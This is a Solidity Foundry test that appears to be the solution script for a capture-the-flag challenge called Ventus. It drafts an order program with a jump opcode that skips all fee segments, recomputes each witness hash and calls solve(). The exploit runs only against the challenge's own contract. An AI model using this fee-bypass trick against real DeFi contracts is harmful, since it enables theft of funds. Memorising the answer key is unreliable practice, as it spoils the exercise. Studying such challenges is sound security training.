// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import "../src/challenge/Challenge.sol";

interface IERC20Like {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
}

interface IVentusChallenge {
    function register() external returns (bool);
    function isSolved() external view returns (bool);
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isRegistered(address learner) external view returns (bool);
    function isInitialized(address learner) external view returns (bool);
    function problemHash() external pure returns (bytes32);

    function challengeInfo()
        external
        view
        returns (
            address tokenInAddress,
            address tokenOutAddress,
            address routerAddress,
            address vaultAddress,
            address makerAddress,
            uint256 orderId,
            bytes32 strategyHash
        );

    function baselineInByLearner(address learner) external view returns (uint256);
    function baselineOutByLearner(address learner) external view returns (uint256);
    function budgetByLearner(address learner) external view returns (uint256);

    function beginProgramDraft(uint40 deadline) external;
    function stageControlOpcode(uint8 opcode) external;
    function stageControlToken(address token) external;
    function stageControlTarget(uint16 jumpTarget) external;
    function commitControlSegment(bytes32 controlNote)
        external
        returns (bytes32 controlDigest);
    function appendFlatFeeSegment(uint16 bps) external;
    function appendProgressiveFeeSegment(uint16 bps) external;
    function appendProtocolFeeSegment(uint16 bps) external;
    function appendSaltSegment(bytes8 saltValue) external;
    function appendSwapSegment() external;
    function commitProgramDraft() external returns (bytes32 programHash);
    function attestProgramDraft(bytes32 witness)
        external
        returns (bytes32 expectedWitness);
    function armExecutionWindow(bytes32 witness)
        external
        returns (bytes32 expectedWitness);
    function openExecutionWindow(uint256 orderId) external;

    function executionCheckpointContext()
        external
        view
        returns (
            bool pending,
            uint256 nextSliceCount,
            uint256 spentIn,
            uint256 receivedOut,
            bytes32 checkpointAnchor
        );

    function stageExecutionSlice(uint256 fills, bytes32 note)
        external
        returns (bytes32 stageDigest);
    function executeExecutionSlice(uint256 fills)
        external
        returns (uint256 amountIn, uint256 amountOut);
    function checkpointExecution(bytes32 witness) external;
    function preFinalizeExecutionWindow(bytes32 witness)
        external
        returns (bytes32 expectedWitness);
    function finalizeExecutionWindow() external;
    function sealExecutionWindow(bytes32 witness)
        external
        returns (bytes32 expectedWitness);
}

contract SolveTest is Test {
    uint8 private constant OP_JUMP = 3;
    uint8 private constant _DRAFT_BEGUN = 1;
    uint8 private constant _DRAFT_CONTROL_OPCODE = 2;
    uint8 private constant _DRAFT_CONTROL_TOKEN = 3;
    uint8 private constant _DRAFT_CONTROL_TARGET = 4;

    IVentusChallenge internal challenge;

    function setUp() public {
        challenge = IVentusChallenge(address(new Challenge()));
    }

    function testExploit() public {
        address learner = makeAddr("learner");
        vm.startPrank(learner, learner);

        // 1) register + initialize learner
        challenge.register();
        assertTrue(challenge.isRegistered(learner), "not registered");
        assertTrue(challenge.isInitialized(learner), "not initialized");

        // 2) gather static context
        (
            address tokenInAddr,
            ,
            ,
            ,
            ,
            uint256 orderId,

        ) = challenge.challengeInfo();
        IERC20Like tokenIn = IERC20Like(tokenInAddr);

        uint256 baselineIn = challenge.baselineInByLearner(learner);
        uint256 baselineOut = challenge.baselineOutByLearner(learner);
        uint256 budget = challenge.budgetByLearner(learner);
        bytes32 pHash = challenge.problemHash();

        assertEq(baselineIn, 12 ether, "unexpected baselineIn");
        assertEq(budget, 12 ether, "unexpected budget");

        // 3) draft program with OP_JUMP to skip fee opcodes at runtime
        uint40 deadline = uint40(block.timestamp + 1 days);
        uint16 jumpTarget = _xycOpcodeOffset(); // 33

        challenge.beginProgramDraft(deadline);
        challenge.stageControlOpcode(OP_JUMP);
        challenge.stageControlToken(address(0));
        challenge.stageControlTarget(jumpTarget);

        bytes32 controlNote = _deriveControlNote(
            learner,
            address(challenge),
            deadline,
            OP_JUMP,
            address(0),
            jumpTarget,
            baselineIn,
            budget,
            pHash
        );
        challenge.commitControlSegment(controlNote);

        challenge.appendFlatFeeSegment(1000);
        challenge.appendProgressiveFeeSegment(600);
        challenge.appendProtocolFeeSegment(1000);
        challenge.appendSaltSegment(bytes8(uint64(0xfeedfacecafebeef)));
        challenge.appendSwapSegment();

        bytes32 programHash = challenge.commitProgramDraft();

        // 4) attest + arm + open window
        bytes32 draftWitness = keccak256(
            abi.encodePacked(
                learner,
                address(challenge),
                orderId,
                programHash,
                baselineIn,
                baselineOut,
                budget,
                pHash
            )
        );
        challenge.attestProgramDraft(draftWitness);

        bytes32 armWitness = keccak256(
            abi.encodePacked(
                learner,
                address(challenge),
                orderId,
                programHash,
                draftWitness,
                baselineIn,
                baselineOut,
                budget,
                pHash
            )
        );
        challenge.armExecutionWindow(armWitness);
        challenge.openExecutionWindow(orderId);

        // 5) execute 3 slices x 4 fills = 12 input total
        tokenIn.approve(address(challenge), type(uint256).max);
        _runSlice(4, learner, orderId, programHash, draftWitness, baselineIn, budget);
        _runSlice(4, learner, orderId, programHash, draftWitness, baselineIn, budget);
        _runSlice(4, learner, orderId, programHash, draftWitness, baselineIn, budget);

        // 6) pre-finalize -> finalize -> seal
        (
            bool pending,
            uint256 nextSliceCount,
            uint256 spentIn,
            uint256 receivedOut,
            bytes32 checkpointAnchor
        ) = challenge.executionCheckpointContext();
        assertFalse(pending, "pending checkpoint left");

        uint256 sliceCount = nextSliceCount - 1;
        bytes32 preFinalizeWitness = keccak256(
            abi.encodePacked(
                learner,
                address(challenge),
                orderId,
                checkpointAnchor,
                sliceCount,
                spentIn,
                receivedOut,
                programHash
            )
        );
        challenge.preFinalizeExecutionWindow(preFinalizeWitness);
        challenge.finalizeExecutionWindow();

        bytes32 sealWitness = keccak256(
            abi.encodePacked(
                learner,
                address(challenge),
                orderId,
                checkpointAnchor,
                sliceCount,
                spentIn,
                receivedOut,
                programHash
            )
        );
        challenge.sealExecutionWindow(sealWitness);

        // 7) solve
        (, bool solved, ) = challenge.solve();
        assertTrue(solved, "solve() returned false");
        assertTrue(challenge.isSolved(), "challenge not solved");
        vm.stopPrank();
    }

    function _runSlice(
        uint256 fills,
        address learner_,
        uint256 orderId,
        bytes32 programHash,
        bytes32 draftWitness,
        uint256 baselineIn,
        uint256 budget
    ) internal {
        (
            bool pending,
            uint256 nextSliceCount,
            uint256 spentIn,
            uint256 receivedOut,
            bytes32 checkpointAnchor
        ) = challenge.executionCheckpointContext();
        assertFalse(pending, "checkpoint already pending");

        bytes32 note = keccak256(
            abi.encodePacked(
                learner_,
                address(challenge),
                orderId,
                checkpointAnchor,
                nextSliceCount,
                fills,
                programHash,
                draftWitness
            )
        );

        bytes32 expectedStageDigest = keccak256(
            abi.encodePacked(
                learner_,
                address(challenge),
                orderId,
                checkpointAnchor,
                nextSliceCount,
                fills,
                baselineIn,
                budget,
                programHash
            )
        );

        bytes32 gotStageDigest = challenge.stageExecutionSlice(fills, note);
        assertEq(gotStageDigest, expectedStageDigest, "stage digest mismatch");

        (uint256 amountIn, uint256 amountOut) = challenge.executeExecutionSlice(fills);

        bytes32 checkpointWitness = keccak256(
            abi.encodePacked(
                learner_,
                orderId,
                checkpointAnchor,
                nextSliceCount,
                spentIn + amountIn,
                receivedOut + amountOut,
                programHash
            )
        );

        challenge.checkpointExecution(checkpointWitness);
    }

    function _xycOpcodeOffset() internal pure returns (uint16) {
        // [deadline:7] [control-jump:4] [flat:4] [progressive:4] [protocol:4] [salt:10] [xyc:2]
        return uint16(7 + 4 + 4 + 4 + 4 + 10);
    }

    function _deriveControlNote(
        address learner_,
        address challengeAddr,
        uint40 deadline,
        uint8 opcode,
        address token,
        uint16 jumpTarget,
        uint256 baselineIn,
        uint256 budget,
        bytes32 pHash
    ) internal pure returns (bytes32) {
        bytes32 trace0 = keccak256(
            abi.encodePacked(learner_, deadline, challengeAddr, uint256(_DRAFT_BEGUN))
        );
        bytes32 trace1 = keccak256(
            abi.encodePacked(trace0, abi.encodePacked(opcode), uint8(_DRAFT_CONTROL_OPCODE))
        );
        bytes32 trace2 = keccak256(
            abi.encodePacked(trace1, abi.encodePacked(token), uint8(_DRAFT_CONTROL_TOKEN))
        );
        bytes32 trace3 = keccak256(
            abi.encodePacked(trace2, abi.encodePacked(jumpTarget), uint8(_DRAFT_CONTROL_TARGET))
        );

        return keccak256(
            abi.encodePacked(
                learner_,
                challengeAddr,
                deadline,
                trace3,
                opcode,
                token,
                jumpTarget,
                baselineIn,
                budget,
                pHash
            )
        );
    }
}
